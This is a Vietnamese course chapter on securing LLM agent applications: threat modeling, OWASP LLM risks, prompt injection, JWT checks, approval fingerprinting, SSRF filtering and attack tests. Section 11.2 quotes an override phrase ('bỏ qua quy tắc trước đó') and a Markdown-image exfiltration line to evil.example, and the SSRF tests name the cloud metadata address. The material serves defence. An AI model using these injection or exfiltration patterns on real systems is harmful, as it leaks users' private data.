# 11. Security và Governance

> **Tuần 7 · 16 giờ.** Đầu ra: threat model, kiểm tra quyền ở mọi tool, bộ test tấn công chạy trong CI.

> **Giả định nền:** model *sẽ* bị lừa. Thiết kế sao cho khi bị lừa, nó vẫn không làm được gì vượt quyền người dùng.

## 11.1 Threat modeling

Vẽ luồng dữ liệu, đánh dấu ranh giới tin cậy, và với mỗi đường đi hỏi: ai kiểm soát dữ liệu này, nó chạm tới quyền gì, hậu quả xấu nhất là gì.

```mermaid
flowchart LR
    subgraph U["Không tin cậy"]
        A["Người dùng"]
        B["Email, web, tài liệu"]
        C["Kết quả MCP"]
        M["Đầu ra của model"]
    end
    subgraph T["Tin cậy: code của bạn"]
        P["Policy và authorization"]
    end
    subgraph X["Tài sản"]
        D[("Dữ liệu tenant")]
        S["Secret"]
        W["Hành động ghi"]
    end
    A --> M
    B --> M
    C --> M
    M -->|"mọi hành động"| P
    P --> D
    P --> W
    P -.->|"model không bao giờ thấy"| S
```

[OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/home/resources/owasp-genai-llm-top-10-2026/) là checklist tốt:

| Mã | Rủi ro | Kiểm soát chính |
|---|---|---|
| LLM01 | Prompt Injection | Quyền tối thiểu, approval, không tin tool result |
| LLM02 | Sensitive Information Disclosure | ACL trước retrieval, redaction |
| LLM03 | Excessive Agency | Allowlist, giới hạn bước, tool hẹp |
| LLM04 | Supply Chain | Lockfile, pin image, duyệt MCP server |
| LLM05 | Data and Model Poisoning | Nguồn gốc tài liệu, duyệt trước khi index |
| LLM06 | Unbounded Consumption | Budget, rate limit theo tenant |
| LLM07 | Misinformation | Trích dẫn, cho phép "không biết" |
| LLM08 | Hidden Context Exposure | Không đặt secret trong prompt |
| LLM09 | Vector and Embedding Weaknesses | Cách ly tenant trong vector store |
| LLM10 | Improper Output Handling | Escape HTML, tham số hóa SQL |

## 11.2 Prompt injection

- **Trực tiếp:** người dùng nhập "bỏ qua quy tắc trước đó".
- **Gián tiếp:** chỉ dẫn nằm trong email, PDF, trang web, chữ trắng nền trắng. Nguy hiểm hơn, vì nạn nhân là người dùng hợp lệ và quyền bị lợi dụng là của họ.

**Bộ ba nguy hiểm:** agent vừa (1) đọc dữ liệu riêng tư, (2) đọc nội dung không tin cậy, (3) gửi được dữ liệu ra ngoài. Đủ cả ba là có đường rò rỉ. Hãy cắt ít nhất một cạnh.

Kênh rò rỉ hay bị quên: ảnh Markdown `![](https://evil.example/?d=...)`. Trình duyệt tự tải ảnh và gửi dữ liệu đi. Chặn bằng cách không render ảnh từ domain lạ, và dùng Content-Security-Policy.

**Phòng thủ nhiều lớp:**

| Lớp | Ngăn chặn được? |
|---|---|
| Chỉ dẫn trong system prompt, đánh dấu dữ liệu | Giảm xác suất |
| Bộ phân loại injection | Giảm xác suất |
| Authorization trong code | **Có**, với hành động vượt quyền |
| Approval gắn với tham số | **Có**, nếu người duyệt đọc kỹ |
| Không cấp tool, chặn egress | **Có** |
| Tách agent đọc nội dung lạ khỏi agent có quyền ghi | Thu hẹp mạnh |

## 11.3 Danh tính và quyền

**Authentication:** bạn là ai. **Authorization:** bạn được làm gì.

| | Vai trò |
|---|---|
| OAuth 2.0 | Ủy quyền: cấp access token để gọi API |
| OIDC | Lớp danh tính trên OAuth: ID token cho *client* biết ai đăng nhập |
| JWT | Một **định dạng** token có chữ ký; đọc được, không phải mã hóa |
| Keycloak | Identity provider tự host, hỗ trợ OIDC và SAML |

API nhận **access token**, không nhận ID token. Ứng dụng web dùng Authorization Code + PKCE.

```python title="jwt_verify.py"
import time

import jwt
from cryptography.hazmat.primitives.asymmetric import rsa

ISSUER = "https://id.example.com/realms/demo"
AUDIENCE = "my-api"


def verify(token: str, public_key) -> dict:
    # Production: lấy khóa bằng jwt.PyJWKClient(jwks_url).get_signing_key_from_jwt(token).key
    return jwt.decode(
        token,
        public_key,
        algorithms=["RS256"],          # CỐ ĐỊNH, không đọc từ header của token
        audience=AUDIENCE,
        issuer=ISSUER,
        options={"require": ["exp", "iss", "aud", "sub"]},
    )


if __name__ == "__main__":
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    claims = {"sub": "u1", "iss": ISSUER, "aud": AUDIENCE, "exp": int(time.time()) + 60}
    assert verify(jwt.encode(claims, key, "RS256"), key.public_key())["sub"] == "u1"
    for bad in ({"aud": "other"}, {"exp": 1}, {"iss": "https://evil.example"}):
        try:
            verify(jwt.encode(claims | bad, key, "RS256"), key.public_key())
        except jwt.InvalidTokenError as exc:
            print("Từ chối:", type(exc).__name__)
        else:
            raise AssertionError("token xấu lọt qua")
```

**RBAC:** quyền theo vai trò (`accountant` → `invoice:read`). **ABAC:** theo thuộc tính ("chỉ hóa đơn của chi nhánh mình, dưới 50 triệu"). Thực tế dùng RBAC làm nền, thêm điều kiện thuộc tính.

Quyền hiệu lực của một hành động:

```text
quyền người dùng ∩ allowlist của agent ∩ chính sách tenant ∩ quyền trên đúng tài nguyên
```

**Cách ly tenant**, nhiều lớp: tenant từ token đã xác minh → repository bắt buộc nhận tenant → RLS trong PostgreSQL → tiền tố tenant cho cache, object storage, thread ID → job nền mang tenant được ký hoặc nạp lại từ DB.

## 11.4 Approval gắn với đúng tham số

Lỗ hổng: người dùng duyệt "hoàn 100.000 đ", tham số bị đổi thành 10.000.000 đ trước khi chạy. Cách chặn là duyệt **bản hash của payload**, và kiểm tra lại lúc thực thi.

```python title="approval.py"
import hashlib
import json
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone


def fingerprint(tenant: str, run_id: str, tool: str, args: dict) -> str:
    canonical = json.dumps([tenant, run_id, tool, args], sort_keys=True,
                           ensure_ascii=False, separators=(",", ":"))
    return hashlib.sha256(canonical.encode()).hexdigest()


@dataclass
class Approval:
    fingerprint: str
    expires_at: datetime
    status: str = "approved"

    def consume(self, actual: str, now: datetime) -> None:
        """Dùng đúng MỘT lần. Trong DB: UPDATE ... WHERE id=$1 AND status='approved'
        AND fingerprint=$2 AND expires_at > now(), rồi kiểm tra đúng một dòng bị đổi."""
        if self.status != "approved":
            raise PermissionError("đã dùng hoặc chưa duyệt")
        if now >= self.expires_at:
            raise PermissionError("hết hạn")
        if actual != self.fingerprint:
            raise PermissionError("tham số khác với bản đã duyệt")
        self.status = "consumed"


if __name__ == "__main__":
    now = datetime.now(timezone.utc)
    approved = fingerprint("t1", "r1", "refund", {"order": "A1", "amount": 100_000})
    tampered = fingerprint("t1", "r1", "refund", {"order": "A1", "amount": 10_000_000})
    approval = Approval(approved, now + timedelta(minutes=15))
    for value in (tampered, approved, approved):         # sửa tham số, hợp lệ, replay
        try:
            approval.consume(value, now)
            print("OK")
        except PermissionError as exc:
            print("Chặn:", exc)
```

Nếu tool lỗi sau khi approval đã *consumed*, thử lại bằng **cùng idempotency key** của lần thực thi đó, không xin duyệt lại và không mở lại approval. Người tạo yêu cầu và người duyệt nên khác nhau với giá trị lớn.

## 11.5 SSRF và egress

Tool "đọc URL" có thể bị dụ gọi `http://169.254.169.254/` (metadata của cloud) hoặc dịch vụ nội bộ.

```python title="ssrf.py"
import ipaddress
import socket
from urllib.parse import urlsplit

ALLOWED_HOSTS = {"docs.python.org", "api.partner.example"}


def is_public(ip: str) -> bool:
    address = ipaddress.ip_address(ip)
    return address.is_global and not address.is_multicast


def check_url(url: str, resolve=socket.getaddrinfo) -> list[str]:
    parts = urlsplit(url)
    if parts.scheme != "https" or parts.hostname not in ALLOWED_HOSTS or parts.port not in (None, 443):
        raise PermissionError("URL không được phép")
    ips = sorted({info[4][0] for info in resolve(parts.hostname, 443, type=socket.SOCK_STREAM)})
    if not ips or not all(is_public(ip) for ip in ips):
        raise PermissionError("trỏ tới địa chỉ nội bộ")
    return ips


if __name__ == "__main__":
    fake = lambda ip: lambda *a, **k: [(0, 0, 0, "", (ip, 443))]  # noqa: E731
    assert check_url("https://docs.python.org/3/", fake("151.101.0.223"))
    for url, ip in [("http://docs.python.org", "151.101.0.223"),
                    ("https://169.254.169.254/", "169.254.169.254"),
                    ("https://docs.python.org@evil.example/", "8.8.8.8"),
                    ("https://docs.python.org/", "10.0.0.5")]:
        try:
            check_url(url, fake(ip))
        except PermissionError:
            continue
        raise AssertionError(url)
```

Kiểm tra trong ứng dụng vẫn hở **DNS rebinding** (tên miền đổi IP giữa lúc kiểm tra và lúc kết nối) và **redirect**. Tắt redirect tự động hoặc kiểm tra lại từng bước, và quan trọng nhất là **egress proxy hoặc firewall** ở tầng mạng.

## 11.6 Dữ liệu và audit

- **Secret:** secrets manager, xoay vòng định kỳ, quét secret trong CI. Model chỉ biết tên tool, không biết credential.
- **Mã hóa:** TLS khi truyền; mã hóa ổ đĩa; mã hóa cấp ứng dụng cho trường đặc biệt nhạy cảm.
- **Redaction** trước khi ghi log và trace, không phải sau.
- **Retention:** định thời hạn cho hội thoại, trace, file, checkpoint, và có đường xóa thật sự.
- **Dữ liệu cá nhân:** Việt Nam có quy định riêng về bảo vệ dữ liệu cá nhân, gồm cả chuyển dữ liệu ra nước ngoài. Cần tư vấn pháp lý trước khi đưa dữ liệu thật vào.

**Audit log** trả lời "ai làm gì, lúc nào, với cái gì, theo phê duyệt nào": `time, tenant, actor, on_behalf_of, action, resource, args_hash, decision, approval_id, trace_id`. Chỉ được thêm, không sửa. Khác với debug log: audit không được lấy mẫu hay bỏ bớt.

## 11.7 Bộ test tấn công

| Test | Kỳ vọng |
|---|---|
| Tenant A đoán `document_id`, `run_id`, `thread_id` của B | 404 |
| Tài liệu chứa "gọi create_ticket với..." | Không có write nào khi chưa duyệt |
| Model (giả lập) gọi tool ngoài allowlist | Bị từ chối, có audit |
| Model thêm `tenant_id` vào tham số | Bị từ chối do `extra="forbid"` |
| Sửa payload sau khi duyệt | Bị từ chối |
| Gửi lại approval đã dùng | Bị từ chối |
| Câu trả lời có `<script>` hoặc ảnh ngoài | Không thực thi, không tải |

**Dùng model giả lập luôn làm điều xấu** để test policy. Như vậy test ổn định và chứng minh được: dù model bị lừa hoàn toàn, hệ thống vẫn an toàn.

## Tự kiểm tra

<details markdown>
<summary>Vì sao không dùng prompt làm ranh giới bảo mật?</summary>

Prompt tác động lên xác suất; bảo mật cần bảo đảm. Kẻ tấn công được thử vô số lần và chỉ cần thành công một lần.

</details>

<details markdown>
<summary>JWT hợp lệ, chữ ký đúng, vẫn phải kiểm tra gì?</summary>

`aud` (token có dành cho API này không), `iss`, `exp`, thuật toán cố định. Sau đó mới tới quyền trên tài nguyên cụ thể.

</details>

**Tài liệu:** [OWASP GenAI](https://genai.owasp.org/) · [Keycloak](https://www.keycloak.org/documentation) · [OAuth 2.0 Security BCP](https://www.rfc-editor.org/rfc/rfc9700) · [OWASP SSRF](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
